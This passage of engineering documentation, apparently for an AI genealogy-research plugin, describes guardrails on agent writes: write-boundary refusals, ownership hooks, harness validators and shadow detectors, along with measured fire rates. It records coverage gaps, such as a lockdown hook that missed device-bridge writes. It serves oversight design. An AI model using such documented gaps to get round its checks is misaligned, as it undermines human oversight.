| n/a | Assertion correction reaches its materialized fact | engine (MCP tool) — so Cowork, hosted, both harnesses | a `place`/`standard_place`/`date`/`value` corrected on an assertion never reaching the tree fact already materialized from it | **enforcing as a WRITE, not a refusal** — the write being made is the legitimate one, so there is nothing for a boundary check to refuse, and ADR-0009 constraint 6 rules out a gate no call shape can satisfy. Eight advisories ride it, none blocking: no fact carries the backlink; the fact holds a value this assertion never asserted (another source corroborated it); the assertion's value is malformed rather than withdrawn; the assertion has been re-classified so the fact no longer matches its type; a field was DELETED from the fact; the rewritten fact is `primary` (a concluded value a proof summary may cite); a `place` corrected without its `standard_place`; and a `date` corrected without its `standard_date`. A ninth, the country-contradiction clear, rides the same channel. Every advisory that describes a CHANGE is discarded if the rewrite is rolled back |
| below | Tree fact agrees with its linked assertion | unit harness (inside a paid per-skill run) **and** the e2e harness, where it reports rather than fails | a backlinked fact whose `place`/`standard_place`/`date`/`value` disagrees with the assertion it was minted from | **enforcing on unit, reporting on e2e.** One predicate, `find_tree_facts_disagreeing_with_assertions`: the universal validator asserts on it, while `collect_post_hoc_shadow` emits its findings as a shadow kind live and `replay_post_hoc` recomputes them offline, so the plane the card was filed off is now covered — as a measured number, not a gate. Still green by construction on today's unit corpus, where no run both mints a backlinked fact and corrects its assertion; the shadow bucket likewise reads zero so far, over a small live population. Its falsifiable halves are `eval/harness/tests/unit/test_tree_fact_assertion_agreement_validator.py` and `eval/harness/tests/unit/test_post_hoc_shadow.py` |
| below | Fact rewrite authorized by tool identity | unit harness only, and only inside a paid per-skill run | an extraction write touching `tree.gedcomx.json`'s `persons` for anything other than that rewrite. No skill or agent is added to the row's `callers` for it, which would also authorize adding an unsourced person and setting `primary`; `research_append`/`extraction_append` are authorized as TOOLS, and only when the whole persons delta is mirrored attributes on facts that already carried the same backlink, plus `primary` cleared by `research_append`'s claim rule (Decision 34); on tree `relationships`, `research_append` is authorized only when the whole delta is cleared `primary` on Couple facts | **enforcing there, nowhere else** (the same reasoning that authorizes `merge_tree_persons` on the research side — anything the substitution does not explain still fails) |
| §5 | `primary` follows its claim (`primary-claimed`) | engine (MCP tool), so Cowork, hosted, both harnesses | a `tree_edit`/`tree_correct` write that leaves a fact `primary` that no live affirmed claim at `probable` or better covers, where the call set the flag or moved a claimed fact's type, date, place or value off its claim (Decision 34). A primary no claim covered (legacy or imported) is never its finding when corrected. `research_append` clears `primary` on a fact whose covering claim the same call lowered or removed, riding the assertion rewrite's write and rollback, and a merge never sets it | **warn** (`Will be refused:`, naming the holder and fact id) until Stage 1c |
| §5 | A ruled-out pair is not added | engine (MCP tool), so Cowork, hosted, both harnesses | `add_relationship`, new edge or corroboration (the existing edge it would land on included), of a pair a live `disproved` claim covers, or an `update_relationship` retype onto a covered subtype (Decision 10 of `docs/plan/conclusion-tree.md`). A disproof naming a subtype covers only that subtype, untyped and Biological reading as one; an untyped disproof covers the whole pair. The error names the summary and claim | **enforcing** (refuses at once: no disproved claim existed before Stage 1b) |
| §5 | Merge claim warnings | engine (MCP tool), so Cowork, hosted, both harnesses | a `merge_tree_persons` merge that leaves the claims in a state research_append's rules 2, 9 or 12 warn about and did not before, or re-creates a ruled-out pair that no claim covering it already ruled out before (Decision 13; `merge-gedcomx-spec.md` §5b.2 item 6; subtype scope as the row above). Each is a warning the gate asks the caller to justify. They fire only where a summary carries claims, which today's agents write rarely | **enforcing** through the warning gate |
| §5 | A merge rests on an identity decision | engine (MCP tool), so Cowork, hosted, both harnesses | a `merge_tree_persons` pair no live affirmed `identity` claim at `probable` or better covers (Decision 13 of `docs/plan/conclusion-tree.md`). The warning `mergeIdentity` is justified by the user's instruction, quoted. Fires on every merge with no such claim | **enforcing** through the warning gate |
| §5 | An import is removed only with a disproof or a justification | engine (MCP tool), so Cowork, hosted, both harnesses | a `tree_correct remove` of a fact or edge the import baseline reads as an import, which no live `disproved` claim covers (Decision 7) | **enforcing** through the warning gate |
| §5 | A retype names its claim | engine (MCP tool), so Cowork, hosted, both harnesses | a `tree_correct update_relationship` to a subtype no live affirmed claim on the pair names (Decision 32) | **enforcing** through the warning gate |
| §5 | Unjustified genealogical warnings | engine (MCP tool), so Cowork, hosted, both harnesses | a tree write (`tree_edit`, `tree_correct`, `merge_tree_persons`, `materialize_facts`) that introduces a genealogical warning (a `person_warnings` check absent before and present after) without a `warningJustifications` entry for each introduced warning id, **except** the tags in `GATE_EXEMPT_TYPES` (membership and rationale: `person-warnings-tool-spec.md`). A **merge** that surfaces a contradiction NEITHER predecessor carried does introduce it and must be justified; one the collapsed person already carried is remapped to the survivor and needs nothing. Relationship endpoints are read from `parent`/`child` as well as `person1`/`person2`: reading only the Couple pair meant a parentage write marked nobody as touched and the gate could not fire on one at all; unexempted it refuses 419 of 2266 (18.5%) parentage edges, 67 of 2266 (3.0%) after the exemptions, measured at a36651a33 with `dev/measure-parentage-gate-rate.ts` (re-measured 2026-11-04: 104 of 2593 (4.0%) after the exemptions, up from 101 on the same trees once the `hasDeathBeforeChildBirth*` tags became per-child; re-measured 2026-11-06 over 236 trees: 106 of 2619 after the impossibility checks, up from 104 on the same trees, and both added edges are `hasSpouseWhoIsAncestor` on one tree's parent loop, a real error; re-measured on 2026-11-09 over the same 236 trees: 118 of 2619 (4.5%) measured at 7c17dbb9c once `hasInterleavedChildrenIgnoreSimilarSpouses` gates, up from 106 measured at the branch's base ca2a92571, all 12 added edges `hasInterleavedChildrenIgnoreSimilarSpouses`: the six witness edges of each of two trees, `jimmie-jewel-neal` and `victoriano-macatangay-parents`). `earliestChildBirthToBirth12` and its relative form are deliberately NOT exempt: at cutoff 12 the tag fires when a child is born BEFORE their parent across the whole birth-like family (`hasChildBornBeforeParent`, which gates too, reads Birth facts only), and exempting it let every gated writer accept one. Both are emitted once per impossible CHILD rather than once per parent: keyed on one child, a second impossible child either refused or LANDED depending only on whether the parent already carried that key, and the landing case is a real corpus shape. Warnings are computed one relationship hop out from the touched set, because `calculateWarnings` anchors a `relatives*` warning on a relative and the before side cannot reach that anchor when the path IS the edge being added: without the hop, 16 of 83 refused parentage edges are refused for a warning they did not introduce (`--no-widen-hop`). The hop is not subtract-only in general: on fact writes it ADDS refusals (review measured 37 without, 47 with, the 10 extra all true catches). `project_create` and `research_append`'s linked-fact rewrite are knowingly ungated (false allows). `tree_forget` is exempt. **One parentage case is gated on its own finding:** competing biological parentage (a child gaining a second biological parent of one sex, by a new edge, a merge, or a parent's gender being set) is read from the before and after trees rather than from the introduced warnings, refused under its own warning id `competingParentage|child|sex|parents` (the warning keeps its `tooManyFathers2` / `tooManyMothers2` issue type), which no `warningJustifications` entry passes, and routed to `conflict-resolution` as `conflicts_surfaced`. A parent whose edge reads set aside or ruled out in a proof summary's claims is not counted on either side, here or in the count warnings, so the concluded parent's edge lands beside a set-aside import; a parent with no claim still competes, and with no claims the refusal and its routing are unchanged. A count warning carries no related person, so a child who already held one would hide a new biological father, and a gender change touches the parent while the warning sits on the child. Over the 203 committed e2e final trees, 11 children in 7 runs (6 cases) hold two parents of one sex, all biological (`dev/probe-same-sex-parents.ts`); read one by one, 8 are one person entered twice and 3 name different people, and none is an adoption. Whether a writer agent follows the route rather than justifying is unmeasured. | **enforcing** |
| §5 | Write-boundary invariant | engine (MCP tool) — so Cowork, hosted, both harnesses | a `localities` write whose first place FamilySearch's standard does not hold | **enforcing** |
| §5 | A locality guide is saved one section per call (`localityGuideWholeRefusals`, `expandGuideSections`, research-append-tool-spec §5.14) | engine (MCP tool), so Cowork, hosted, both harnesses | a `localities` append, or an update, that sets `guide_markdown` to anything but `null`; a `guideSection` over 4,000 characters or with no `## ` or `### ` heading line | **enforcing**. The required headings a guide still lacks are returned on every `localities` write, not refused |
| §6 | Claim ownership by caller (`search_stop`) | plugin hook — Cowork, hosted, wherever the plugin loads; and the e2e harness; and the unit harness since 2026-09-02 | an op setting `search_stop.stopped_because` to any non-null value from anything but the `research-exhaustiveness` agent. FIELD-scoped, not section-scoped: `stopped_because: null` is not routed, because the schema makes the field required and question creation (with `stopped_because: null`) would otherwise be denied. Renamed from `exhaustive_declaration.declared === true` gate (2026-10-07); extended to all non-null values by 2026-09-30 ruling | **enforcing** (since 2026-08-23; unproven against a real Cowork payload; the **hosted** binding of this arm is proven by `make hook-smoke` (§6.4)) |

> **§6's "Reaches" claim is narrower than it looks — see §6.1.** Measured
> 2026-08-15: in Cowork with a connected folder the lockdown never fires, because
> project files are written through the **device bridge**, whose tool names its
> matcher does not cover — while `Write`, which it does deny, cannot reach the
> user's files at all. It denies the harmless operation and permits the real one.
> **Closed for `device_commit_files` on 2026-08-18** — predicate *and* matcher,
> the second of which the first attempt shipped without.

> **The caller rows above are the same instrument, asking a different question.**
> The lockdown asks what file a write is going to; a caller rule asks who is
> calling. Its e2e counterpart used to be a separate function, and that is what
> let the two drift: the harness imported the hook's *map* and *reason text*
> while re-implementing the *rule*, so the planes looked single-sourced and were
> not — the copy had no out-of-lane arm at all, and a dedicated agent writing
> outside its section set was denied in Cowork and allowed in e2e. Since
> 2026-08-23 the harness calls the shipped `owner_denied` itself, and since
> 2026-09-02 the unit plane calls it too (`skill_runner.py`'s `pretool_hook`),
> with `test_no_out_of_lane_section_writes` gating on it.

### The ownership declaration: promoted out of Python, still not a hard deny

**Where it lives now.** `docs/specs/schemas/ownership.json` — 21 rows, one per
`(artifact, section)` pair across both project documents, loaded through
`eval/harness/harness/ownership.py`. It replaced two dict literals inside
`eval/harness/validators/test_universal.py`. Each row carries its owner (typed
`skill:` / `agent:`, or `null` with a stated reason), the full permitted caller
set, its writer tools, the enforcement planes it can be checked on, and what the
rule requires / what breaks without it / what the caller should do instead.

Three checks hold it, all free and all running on every push:

- `packages/engine/mcp-server/tests/packaging/ownership-manifest.test.ts` — every
  writable section of both schemas has exactly one row; every owner, caller and
  writer tool resolves to something that ships; and, in the other direction,
  for every writer tool the shipped plugin grants, the rows naming the holder
  for it equal the rows that tool reaches for it. That second direction reads
  the plugin's own `tools:` / `allowed-tools:` frontmatter, the hook's lanes,
  and a writer-tool vocabulary the engine's own document writes must agree
  with, so it cannot be satisfied by the manifest agreeing with itself. A non-owner agent writer is
  declared in `agentCallers`, which no plane reads as a permission —
  `research-schema-spec.md` §4, "Who actually writes a row".
- `eval/harness/tests/unit/test_ownership_manifest.py` — the enforced writer sets
  still equal the pre-promotion literals, pasted in verbatim, plus the four
  declared deltas below. Each delta is a named constant a reviewer can look at.
- `eval/harness/tests/unit/test_universal_validators.py` — the *validators* still
  behave, called directly. They have to be, because `pyproject.toml` sets
  `testpaths = ["tests"]`: `validators/test_universal.py` is outside it, so its
  ownership and no-delete checks are never collected by `make harness-test` and
  their real pass/fail set appears only inside a paid per-skill run.

**What promotion did not change: it is still not a hard deny.** The rows are
enforced on exactly one plane — the harness's universal validator, inside a paid
per-skill eval run. Nothing keys on this manifest in Cowork, on the hosted path,
or at any writer tool. The measurement below is why.

#### Why a tool-boundary deny is still refused — measured

The two literals were the natural candidate for promotion to a write-boundary
deny. **Replayed over the committed corpus, 2026-08-15, they are not:**

> **3,466 of 7,238 write units (47.9%) would have been denied, and at least
> 1,345 of those denials (39%) are provably wrong** independent of who called —
> the section has no row at all, or its only declared owner is a skill the corpus
> never routes to.

**Root cause: there were two vocabularies.** The pytest check diffed the **11**
names in `REQUIRED_SECTIONS`; a tool-boundary deny sees `args.section`, whose
vocabulary is **14** (including the `plan_items` pseudo-section). Four keys
existed on one side only — `plan_items`, `evaluations`, `known_holdings`
(tool-only) and `localities` (table-only) — and those four account for **1,307 of
the 1,314 no-owner denials**. A third key, `log`, was in neither: it is written
by `research_log_append`, which has no `section` argument at all. The manifest
closes the vocabulary gap; what it does not close is everything below.

| Row | False denies | Why |
|---|---:|---|
| `plan_items` absent from the table | **1,134** | the tool defines the section; the table's own comment *blesses* the status flip it would deny |
| `evaluations` absent | 172 | a schema-required section; denying it kills every `gps-mentor` verdict write |
| `hypotheses` → `{hypothesis-tracking}` | 31 | that skill is invoked **0 times in 154 runs** |
| three rows narrower than the prose table they mirror | 72 | incl. `questions` omitting `proof-conclusion` |
| `known_holdings` absent | 1 | the prose table declares owners; the code row is missing |

Repairing those drops the rate to 34.9%; the residue is dominated by attribution
artifact.

**Caller-dependent rows cannot be validated offline at all.** Where both signals
exist, Skill-proximity attribution **disagrees with measured `agent_type` 81
times against 40** — wrong about two thirds of the time. A `Skill` call has no
end marker, so every post-skill orchestrator write is charged to the last-named
skill; median gap 19 tool calls, p90 82, max 359.

**Four sections had no enforced owner at all**, from a separate writer census
over the same corpus. Each now has a row, and the right-hand column is what that
row says:

| Section | Observed | Row as promoted |
|---|---|---|
| `evaluations` | 230 ops, 114/154 runs; **32 of 34 attributable writes are the `gps-mentor` agent** | `agent:gps-mentor`, **hook-enforced since 2026-10-26** (lead ruling 2026-10-12): `OWNED_SECTIONS` reserves the section to the `gps-mentor` agent, closing the main-thread write the lane rule could never see. Since 2026-10-27 the agent writes through the narrow `evaluation_append` in place of the broad `research_append`, and `owner_denied` gates both. The `test_ownership_table` harness check keys on the calling *skill's* name and cannot see an agent, but since 2026-09-02 `test_no_out_of_lane_section_writes` also records the hook's agent-keyed verdict on the unit plane. The loader raises rather than silently dropping an agent caller |
| `localities` | 73 ops, 71 to `locality-guide` | `skill:locality-guide` (`agent:locality-guide` since the skill was converted to an agent), **newly enforced**. The paper row was always correct and had never once been evaluated — the check iterated `REQUIRED_SECTIONS`, which the section is not in |
| `known_holdings` | **zero successful writes corpus-wide** | `owner: null` with a reason. Writable through `research_append`, solicited by nothing; the paper owners the prose table named have never written it, and repeating them here would read as coverage |
| `researcher_profile` | **0 writes, non-empty in 154/154 sidecars** — every fixture seeds it | `owner: null` with a reason. **No tool can write it**; its only route is a raw `Write` the lockdown denies |

**How the declaration is keyed, and why.** On the **union** of three
vocabularies, because each alone leaves a hole: the two schemas' top-level
properties, plus the `plan_items` pseudo-section `research_append`'s `section`
enum defines. Keying on `RESEARCH_APPEND_SECTIONS` alone would drop `log` (written
by `research_log_append`, which takes no `section`) and `researcher_profile`;
keying on the schema alone would drop `plan_items`, the single largest source of
false denies in the replay above.

**Four writer-set changes, and no others.** `localities` is newly enforced, as
above. `assertions` loses `convert-dates`, a grant that was dead on arrival —
the skill's only tool is `convert_calendar`, it holds no writer tool, and none of
its 14 unit tests names `research_append` or `assertions`. A narrowing is the
direction that *can* break a run, which is why it was measured before it was
made. And `questions` gains `proof-conclusion`: the `status -> resolved` transition
it covers was owned by nobody — `proof-conclusion`'s body hands it to
`question-selection`, `question-selection`'s body hands it back, and 150
questions reached `resolved` across 154 runs from 11 different skill contexts.
The prose table, the write-boundary gate's remedy text, and the batches that
write a summary and its resolve together all name `proof-conclusion`. A widening
cannot newly fail a test; the matching skill-body edit is a separate change,
gated on that skill's paid run. And tree `persons`, `relationships` and `sources`
gain `forget-and-rederive` (`TREE_WIDENED` in `test_ownership_manifest.py`): it
holds `tree_forget` and all three rows list that tool (`sources` since its
`source` selector), so it was a writer of those sections that no row named — found by the actual-writer guard. The skill has
no unit suite, so no graded run reads this writer set.

**Two declared contradictions that turn out not to be defects**, recorded rather
than repaired:

- `hypotheses` names a skill the e2e corpus routes to **zero** times, and
  `timelines` had no e2e writer until the setup step's `timeline_build` (2026-11).
  The rows stay enforced because the unit corpus exercises both — 14 tests and 10
  respectively when this was recorded.
- `citation` is allowed on research `sources` and forbidden on tree `sources`,
  while `research_append` mints a tree source in the same call, so **`citation`
  can never create a source**. Read as a structural impossibility when it was
  first measured; it is intended. citation's own description says it never
  creates source entries and routes a new record to extraction (`extraction_append`).

One name was checked and found already gone: 49 corpus writes are attributed to
`assertion-classification`, a skill that stopped shipping when extraction
absorbed it. It appears in no row, and the manifest lint now fails any owner or
caller that does not resolve to a shipped skill directory or agent file.

**A neighbouring gap, closed in the same change.** The list the ownership checks
used to iterate is also read by two *other* validators — no-entries-deleted and
id-references-resolve — so `localities`, `evaluations` and `known_holdings` were
exempt from the no-delete rule the prose ownership table states for all three.
All three sections are now in it.

Measured before it was switched on, the same way `localities` ownership was:
zero deleted ids in any section across 153 committed e2e runs, including the ten
sections already covered; 9 unit tests run against a scenario carrying entries in
any of the three; and all three sections require an `id`, which is what the check
keys on. What makes it close to free is upstream of the corpus, though —
`research_append`'s op enum is `append | update` with **no delete at all**, so
the only route to a deleted entry is a raw file write, which is already a
violation on two other counts.

The list was called `REQUIRED_SECTIONS` and was neither: it omitted `evaluations`,
which the schema does require, and it now carries sections the schema makes
optional. It is the diff set, so it is named `DIFFED_SECTIONS`. It holds every
top-level property except `researcher_profile`, which is an object rather than an
array of id-bearing entries and so has nothing for either check to read; and
`warning_justifications`, whose entries carry no `id`. A new section is added to
it by hand (`docs/architecture.md` §6, "Add a field or section"), and
`eval/harness/tests/unit/test_section_tables.py` holds it equal to the engine's
`ID_PREFIXES` sections, less the `plan_items` pseudo-section.

### What is actually in the shadow-to-graduate pipeline

Measured over the whole corpus, `make e2e-guardrail-shadow REPLAY=1 SINCE=all`,
159 runs, 2026-08-23. **Read the STORED and REPLAYED columns as different
questions** — the distinction is the single most important thing on this page,
and getting it wrong is what made three checks look dead for a fortnight:

| Check | Stored | Replayed | Status |
|---|---:|---:|---|
| §7 caller-attributed recency | 823 (window 40), 130 runs | n/a — windowed replay, see the table above | **retired permanently**, not queued |
| §8 live `same_person` provenance | — | — | **graduated 2026-09-24** on the writer side: `research_append` refuses the append itself. The e2e hook and detector were **retired at harness v9** (below) |
| §7.5 citation-nulling (`find_citation_nulling_in_conclusions`) | **0**, 0 runs | **0**, of 159 scanned | never observed either way |
| §7.5 citation-nulling, TREE side (`find_citation_nulling_in_tree_sources`) | **0**, 0 runs — arm added 2026-08-25, no run has carried it yet | **111 source(s), across 50 runs**, of 159 scanned | shadow, reported; **deliberately not graduated** — see below |
| §7.5 conflict-unpersisted (`find_unpersisted_conflict_resolutions`) | **6**, across 5 runs, measured at 0b65122bc | **10** summaries across 9 of 194 runs, measured at 0b65122bc | **graduated 2026-09-28** to a `research_append` precondition that refuses the `proof_summaries` write, under ADR-0011's labelled-case rule. The harness detector stays as the document-plane reading, and both replay one case file |
| §7 warnings-unchecked (`find_relationship_writes_without_warnings_check`) | **1**, 1 run | **0 runs**, of 68 scanned (134 skipped), measured at 14737e6f3 | **retargeted (2026-10-06)**: tree writers refuse unjustified warnings at write time, so the check now detects a refusal nothing landed after. The 59-of-158 figure was the RETIRED question and is not comparable. 134 of 202 committed runs are capture-stripped and cannot carry the marker, so they are skipped rather than counted clean |
| §11 unnamed-delegate (`find_protected_writes_by_unnamed_delegate`) | **15**, across 1 run (of 20 that carry any attribution, 159 scanned) | **15**, 1 run | shadow, reported, no graduation count — revisit only if a **second** attributed run flags |
| §11.5 tree-encoding (`find_conclusions_without_tree_encoding`) | **0**, 0 runs | **3**, across 3 runs, of 183 scanned | shadow, reported, and deliberately never a gate: the 2026-08-24 no-override ruling prefers a false allow to a false deny, so this count is calibration for a gate nobody has shipped; 2026-09-23 read: 2/3 fires are false denies (documented negatives), stays WARNING pending a negative-conclusion signal |
| §7.5 tree-fact/assertion agreement (`find_tree_facts_disagreeing_with_assertions`) | **0**, 0 runs — arm added 2026-09-21, no run has carried it yet | **0**, of 184 scanned | shadow, reported; a MEASURED zero over a young population, not a structural one — why, and what would change it, is in `tree-materialization-spec.md` section 4.4 |

The last two rows are measured 2026-09-21, not with the rest. The agreement
check did not exist at the 2026-08-23 sweep; tree-encoding did, and had simply
never been given a row. Their denominators differ because they read different
inputs, not because one sample is larger: tree-encoding needs a fixture's seed
tree and the corpus holds one run without one. Re-measure before quoting any
row — the agreement row's denominator was 183 when it was written and 184 by the
time it was reviewed, a single increment rather than a measured rate, and the
reason no figure on this page is worth quoting second-hand.

Reading the two columns: **stored** is what a run recorded when it ran;
**replayed** is the same detector recomputed now from that run's committed final
state. A stored count therefore measures the corpus's age, not the behaviour —
why that is, and what each number is worth, is under "Re-measure; do not read a
count out of this page" below, stated once.

**§7.5 citation-nulling: the two arms are one reading, and the pair is the
finding.** The research-side arm reads `research.json`, where the
citation is authored; the tree-side arm reads `tree.gedcomx.json`, where
`proof-conclusion` copies it at upload. Over the same 159 runs they measure
**0** and **111 of 171** referenced sources, across 50 runs. That answers the
question a lone zero could not: *"nothing distinguishes the two readings of a
zero"* — the research-side zero is a real invariant (a conclusion's citations are
populated whenever one exists) and worth keeping as a regression pin, and the
failure class the check was built for lives entirely at the upload copy.

**Neither arm graduates on that number, and the tree-side arm least of all.**
A rate is not a decision. `simplified-gedcomx-spec.md` makes the tree citation
upload-populated *by design*, so some fraction of the 111 is
legitimately-not-yet-uploaded evidence that only a genealogist can price — and
the gate that would tell those apart is the thing being measured, not an input to
it. Detect before teaching: a skill edit costs a paid eval run, and until this arm
has been in the corpus for a few live runs there is no baseline such an edit could
be measured against. A follow-on card owns the fix.

**§11 unnamed-delegate stays in shadow — reported, not a gate (lead ruling,
2026-08-21).** One flagged run in 159, and the runs that do not flag mostly carry
no caller attribution at all rather than a clean bill, so the low fire rate is
mostly non-coverage, not compliance. A hard-fail threshold set from a single
example is a coin flip dressed as a number, and graduating was beaten on exactly
that ground. Revisit only if a **second** attributed run flags. The hook and this
detector differ **deliberately**, and this is not drift: the
PreToolUse hook DENIES a main-thread protected write, while the unnamed-delegate
half is only shadow-logged, never denied, until its false-positive rate is
measured — the same split `find_protected_writes_by_unnamed_delegate`'s docstring
records.

The e2e `blocked_context_calls` array was considered for the compliance axis and
is not part of it today: the subagent-only arm is now at 2 of 41 eligible runs,
both fires `image_read` on the main thread in `anders-monsen-ancestry`, while the
owned-section fires the unit harness sees are gated separately, through
`blocked_owned_section_writes` and `test_no_out_of_lane_section_writes`
(see the §6 rows above). So the two planes differ in where they put this event,
not in whether they enforce it — measured at 63f7a6f2e. Whether these two
subagent-only fires now warrant folding the array into the compliance axis is open.

**A zero fire rate is not a licence to graduate.** The citation-nulling check's
own graduation gate reads "only
if the rate is low enough that a fail is a signal and not a wall" — zero is not
"low enough", it is *nobody has seen this detector fire*. Graduating it promotes
an unexercised predicate to a hard failure.

**Every column above counts firings, and no column could count a miss.** The
replay is *aimed at* the false-DENY direction — would this check block work that
was fine — but it does not measure that either, and the distinction matters
because the two halves are argued from it. Twenty lines above, the tree-side arm
records the reason: "the gate that would tell those apart is the thing being
measured, not an input to it." That applies to both directions. In a replay the
check is its own ground truth: a write it does not recognise as a violation
is indistinguishable from a write that is correct, and nothing in the committed
corpus labels violations independently of the detector under test. The
population leans the same way, since committed run logs are converged states and
re-run failures are absent, so every rate on this page is a floor.

So this table can establish that a candidate does not over-fire on real work. It
cannot establish that the candidate catches the class it names — that is
established the way any guard is, by breaking the thing in several shapes and
watching it fire (CLAUDE.md, "A new lint must be proven to fail"). A graduation
argument needs both halves. ADR-0011 ("The bar is inspection, not a rate") now
states the other half as a rule: a labelled case set — must-fire cases in at
least two distinct shapes, plus must-not-fire cases — and, for a guard on two
planes, one JSON case file both planes replay. The guard registry
(`packages/engine/mcp-server/tests/guard-cases/registry.json`) accounts for
every detector here: registered with its case file, owed one because it predates
the rule, or exempt with a reason.

**What each check still owes, on two axes.** The predicates are not the open
question: all three have firing controls, green on every `make harness-test` —
conflict-unpersisted's in its shared case file
(`packages/engine/mcp-server/tests/guard-cases/unpersisted-conflict-resolution.json`),
the other two in `eval/harness/tests/unit/test_skill_invocation.py`. What a predicate control cannot see is the *wiring* — the
detector called with the wrong argument, an entry never stored, a bucket
predicate that misses. That is what "the detector is broken" means here, and it
splits in two:

| | is the zero ambiguous? | has the live store path ever been exercised? |
|---|---|---|
| warnings-unchecked | **no** — 0 corpus fires post-retarget (the 59 were the retired question) | **yes** — `stribling-father-1821/run-2026-08-17_23-35-44`, the corpus's only stored entry |
| conflict-unpersisted | **no** — 10 corpus fires, measured at 0b65122bc; now also refused at the writer tool | **yes** — 6 stored entries across 5 runs, measured at 0b65122bc, among them `robert-lord-children/run-2026-09-16_14-15-30` |
| citation-nulling | **yes** — zero on both axes | **no** |

Both remaining gaps are now closed. citation-nulling's synthetic fixture is
`tests/unit/test_post_hoc_shadow.py`, which drives
`orchestrator.collect_post_hoc_shadow` from a hand-built `research.json` on disk
— the live path, offline and free. warnings-unchecked and conflict-unpersisted
have both since stored entries from live runs, so neither lacks anything on
this axis. The replay plumbing has its own controls in
`tests/unit/test_guardrail_shadow_report.py`, written against sidecar
resolution, seed-tree loading and per-check skip discipline rather than against
the predicates.

**warnings-unchecked — superseded by the engine gate (2026-10-02).**
The 2026-08-23 decline reasoned that the right fix was "moving the check to the
write boundary, where the guardrail runs itself rather than a detector reporting
that nobody asked." The four tree writers (`tree_edit`, `tree_correct`,
`merge_tree_persons`, `materialize_facts`) now refuse a write that introduces
an unjustified genealogical warning. The shadow detector is retargeted: instead
of checking whether `person_warnings` was called after a write, it checks
whether any writer returned `unjustified_warnings` and the agent never re-called
with justifications. The prose "run check-warnings after writes" steps have been
removed from the two bodies whose writes a gated writer covers (`tree-edit`,
`proof-conclusion`). `person-evidence` keeps a SCOPED version: a `pe_` link
goes through `research_append`, not a gated writer, so an imported relative's
pre-existing impossibility is surfaced by nothing else — its step is narrowed
to persons it linked to rather than removed. `init-project` keeps its step: it writes
only through `project_create` and `research_append`, and both are deliberately
ungated (above), so nothing else would surface a warning on an imported tree.

**No eval validator asserts this gate, deliberately.** PR 2 first replaced the
retired `test_check_warnings_runs_after_a_write` validators with
`test_no_unjustified_warning_write` in `validators/test_tree_edit.py` and
`validators/test_person_evidence.py`. Both were removed again, because the
check they performed cannot be expressed at that layer:

- **A real leak is invisible to them.** The thing the gate guarantees is that
  an unjustified write never LANDS. A leak would therefore show up in the tree,
  not in `tool_calls` — and these validators read `tool_calls`.
- **The one path on which they fire is a false positive.** They gated on the
  project having changed, then failed the run if the last refusal had no landed
  writer after it. But "a writer landed after the refusal" is the same fact as
  "the refusal was resolved", so the only way to reach the assertion is a run
  that changed state through an UNGATED writer (`research_append` writing `pe_`
  links) and then correctly abandoned a refused one. Abandoning is exactly what
  the refusal message and both agent bodies tell the agent it may do.
- They were dead on arrival and so never fired: the shared predicate keyed on
  `response_summary`, which only the e2e tier records, while the unit harness
  records `response`. Fixing that key would have turned two inert checks into a
  false-positive generator reddening compliant paid runs.

What enforces the gate is the engine, and what proves it is the engine's own
tests (PR 1). That is the ADR-0011 position — the guardrail lives at the write
boundary — and a second, weaker assertion in the eval layer adds no coverage.
The shadow detector stays: it MEASURES how often a refusal is abandoned without
failing a run on it, which is a different question and a legitimate one.

**What the replay claims, and what it does not.** It is a **behaviour-presence**
measurement: did this shape occur in the corpus at all. It is **not** a per-run
compliance score. `docs/specs/e2e-test-spec.md` ("Historical runs") withholds
that — a replay only scores a run if the checks are pinned to the version that
run executed, and nothing records that version per run — and `docs/architecture.md`
says not to quote a violation rate at all, which is why every figure here is a
count against a named denominator. One check is genuinely affected by the version
gap: `find_unpersisted_conflict_resolutions`'s predicate was corrected after it
first shipped, so replaying it over older runs measures today's rule rather than
the rule those runs ran under. For "did this shape ever occur" that is the right
direction; it is not a historical compliance figure.

Read the status column literally. Only §5 and §6 restrain a real user's session
today; §7 and §8 are measurement over eval runs. §8 cannot port to production
until something is retained to detect against — the hosted path persists no
tool-call ledger.

**§7's status is a finding, not a queue position.** Its graduation was gated on a
false-positive rate that cannot be measured while its success gate reads `Skill`
launch acknowledgements, and a typed spawn's result does not say whether the
agent did the work either (§7) — and no instrument available to the harness observes
skill *completion* (§7, "What the success gate can and cannot see"). Treat that
row as settled unless one of the four skills becomes something that emits a
completion signal; do not re-open it as a calibration task.

The last row is the live, pre-write form of a question §8 already hard-fails
post-run, so its doctrine needs no shadow period — but its *enforcement* does.
It fires in the large majority of runs that link a person, because scoring a
locally-minted tree person is not current agent behavior. Denying on that would
intervene in most of a suite costing $7-25 a run with no evidence for how the
agent recovers, so it records into `guardrail_shadow_violations` and lets the
write through. Graduating it to a deny is gated on these numbers. Note it asks a
stricter question than its §8 counterpart: that one accepts a `same_person`
anywhere in the run, including *after* the link, so link-then-score is a shadow
hit and a post-run pass.

**Re-measure; do not read a count out of this page.** As with §3's table, the
corpus only grows:

```sh
make e2e-guardrail-shadow REPLAY=1 SINCE=all
```

`REPLAY=1` recomputes **the six post-hoc families and the §11 unnamed-delegate
check**: the six §7/§7.5 checks from each run's committed `.final-research.json`
/ `.final-tree.gedcomx.json` sidecars, and §11 from each run's `tool_calls`. Each is a distinct
number from the *stored* count printed above it, and the distinction is the thing
to understand before reading either:

- The **stored** count covers only runs made after each live check shipped. That
  is what made every post-hoc check read zero: citation-nulling shipped
  `2026-08-06`, warnings-unchecked `2026-08-10`, conflict-unpersisted
  `2026-08-12`, against a corpus that is 84% July. Today the stored counts are 1
  (warnings-unchecked, 1 run) and 0 for the other two. This needs no code — each
  committed e2e run produces stored entries by itself.
- Both counts are **branch-scoped** — they read `eval/runlogs/e2e/` in the
  current checkout, so a graded run committed on an unmerged branch is not
  skipped, it is never seen. Read a count off an up-to-date `main` with in-flight
  fixture PRs merged, or it is biased at the moment it is used. Every **e2e**
  corpus reader now states this itself, every time it runs — `describe_window()`
  (`harness/since_window.py`) appends a fixed caveat naming the branch-scope
  limitation to its own printed line when the reader found runs, and each
  reader also prints `branch_scope_note()` directly on its empty-corpus path
  (a bare "No committed runs found" never reaches `describe_window()`, and an
  empty read is exactly the case a reader cannot rule out "the run exists on
  another branch" — see `test_e2e_branch_scope_caveat.py`). The three **unit**-corpus readers
  (`eval-timings`, `judge-report`, `skill-latency`) share the same function
  but only print its line — caveat included — under a `SINCE=` that resolves
  to a cutoff (`SINCE=all` is explicit and prints nothing); bare, they show
  every skill unfiltered and print no window line at all, so there is nothing
  for the caveat to attach to by default.
